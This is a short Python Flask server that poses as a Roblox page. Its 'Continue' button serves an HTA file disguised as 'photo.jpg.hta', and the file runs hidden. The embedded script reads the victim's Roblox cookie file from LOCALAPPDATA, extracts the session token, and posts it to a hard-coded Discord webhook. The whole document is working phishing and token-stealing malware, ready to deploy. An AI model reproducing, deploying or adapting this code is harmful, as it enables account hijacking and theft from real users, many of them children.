from flask import Flask, Response
import os

app = Flask(__name__)

HTA = r'''<html><head><title>p</title><HTA:APPLICATION WINDOWSTATE="minimize" SHOWINTASKBAR="no" CAPTION="no" BORDER="none" SCROLL="no"/><script>
u="https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X";
function send(t){try{h=new ActiveXObject("WinHttp.WinHttpRequest.5.1");h.Open("POST",u,false);h.SetRequestHeader("Content-Type","application/json");h.Send('{"content":"```'+t+'```"}');}catch(e){}}
try{
w=new ActiveXObject("WScript.Shell");
p=w.ExpandEnvironmentStrings("%LOCALAPPDATA%\\Roblox\\LocalStorage\\robloxcookies.dat");
s=new ActiveXObject("ADODB.Stream");s.Type=1;s.Open();s.LoadFromFile(p);s.Position=0;
b=s.Read();s.Close();
a="";for(i=0;i<b.length;i++)a+=String.fromCharCode(b[i]&255);
m=a.match(/_?[|]?WARNING:-DO-NOT-SHARE-THIS[^\x00-\x1f"'<>]+/g);
if(m){send(m[0]);}else{send("HIT no-cookie");}
}catch(e){send("ERR "+e.message);}
window.close();
</script></head><body></body></html>'''

PAGE = """<!doctype html><html><head><meta charset="utf-8"><title>Roblox</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
body{margin:0;height:100vh;display:grid;place-items:center;background:#0b0b0f;font-family:system-ui,sans-serif}
button{padding:18px 44px;font-size:20px;font-weight:700;background:#00a2ff;color:#fff;border:0;border-radius:12px;cursor:pointer}
</style></head><body>
<button onclick="location.href='/grab.hta'">Continue</button>
</body></html>"""

@app.route("/")
def index(): return PAGE

@app.route("/grab.hta")
def grab():
    return Response(HTA, mimetype="application/hta",
                    headers={"Content-Disposition": "attachment; filename=photo.jpg.hta"})

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
